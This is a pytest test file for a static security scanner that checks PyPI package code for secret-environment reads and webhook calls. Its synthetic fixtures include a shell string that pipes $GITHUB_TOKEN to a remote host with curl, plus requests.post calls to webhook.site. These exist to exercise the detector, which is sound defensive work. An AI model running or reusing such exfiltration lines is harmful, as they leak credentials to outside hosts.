"""PyPI data-position regressions; synthetic sources are scanned, never executed."""

import pytest
from hyena_contracts import SignalSeverity
from hyena_sast.pypi import _entry_point, scan_pypi


def scan_source(tmp_path, source, path="pkg/mod.py"):
    target = tmp_path / path
    target.parent.mkdir(parents=True, exist_ok=True)
    target.write_text(source)
    findings, skipped = scan_pypi(tmp_path, [path])
    assert skipped == []
    return findings


def rule(findings, rule_id):
    return [f for f in findings if f.rule_id == rule_id]


@pytest.mark.parametrize(
    "source",
    [
        "# Typical when ANTHROPIC_API_KEY is missing\nx = 1\n",
        '"""Needs ANTHROPIC_API_KEY set."""\nx = 1\n',
        'def f():\n    """Reads GITHUB_TOKEN later."""\n    return 1\n',
        'raise RuntimeError("no credentials (ANTHROPIC_API_KEY or OPENAI_API_KEY)")\n',
        'print("set OPENAI_API_KEY before running")\n',
        'import argparse\np = argparse.ArgumentParser()\np.add_argument("--k", help="defaults to NPM_TOKEN")\n',
        'MSG = "no credentials found (ANTHROPIC_API_KEY or similar) here"\n',
    ],
)
def test_secret_name_in_prose_does_not_emit(tmp_path, source):
    assert rule(scan_source(tmp_path, source), "py-reads-secret-env") == []


def test_confirmed_secret_read_keeps_severity(tmp_path):
    findings = scan_source(
        tmp_path,
        'import os\n# ANTHROPIC_API_KEY is read below\nkey = os.environ["ANTHROPIC_API_KEY"]\n',
    )
    found = rule(findings, "py-reads-secret-env")
    assert len(found) == 1
    assert found[0].severity == SignalSeverity.HIGH
    assert found[0].details["confirmed_source"] is True


def test_secret_in_print_of_env_read_stays_confirmed(tmp_path):
    findings = scan_source(tmp_path, 'import os\nprint(os.environ["GITHUB_TOKEN"])\n')
    found = rule(findings, "py-reads-secret-env")
    assert found and found[0].severity == SignalSeverity.HIGH


@pytest.mark.parametrize(
    "source",
    [
        'NAMES = ["GITHUB_TOKEN", "NPM_TOKEN"]\n',
        'import os\nos.system("echo $GITHUB_TOKEN | curl -d @- host")\n',
        'CMD = "echo $GITHUB_TOKEN and send it to the remote host"\n',
    ],
)
def test_secret_name_lists_and_shell_strings_still_emit(tmp_path, source):
    assert rule(scan_source(tmp_path, source), "py-reads-secret-env")


@pytest.mark.parametrize("part", ["corpus", "fixtures", "fixture", "samples"])
def test_fixture_like_parts_are_development(part):
    assert _entry_point(f"pkg/{part}/a.py", frozenset()) == "development"


@pytest.mark.parametrize(
    "source",
    [
        "# See https://webhook.site/abc for details\n",
        '"""Send a test hook to https://webhook.site/abc."""\n',
        "import argparse\np = argparse.ArgumentParser()\n"
        'p.add_argument("--u", help="callback URL, https://webhook.site/abc")\n',
        'EXAMPLE = "e.g. https://webhook.site/abc"\n',
        'print("for example https://webhook.site/abc")\n',
    ],
)
def test_webhook_url_in_help_or_example_is_info(tmp_path, source):
    found = rule(scan_source(tmp_path, source), "py-webhook-endpoint")
    assert found
    assert all(f.severity == SignalSeverity.INFO and f.tier == "context" for f in found)
    assert all("data_context" in f.details for f in found)


def test_real_webhook_call_keeps_severity(tmp_path):
    findings = scan_source(
        tmp_path,
        'import requests\nURL = "https://webhook.site/abc"\nrequests.post(URL, json={})\n'
        'requests.post("https://webhook.site/def", json={})\n',
    )
    found = rule(findings, "py-webhook-endpoint")
    assert len(found) == 2
    assert all(f.severity == SignalSeverity.LOW for f in found)
    assert all("data_context" not in f.details for f in found)
    assert any(f.rule_id == "py-suspicious-endpoint-contact" for f in findings)
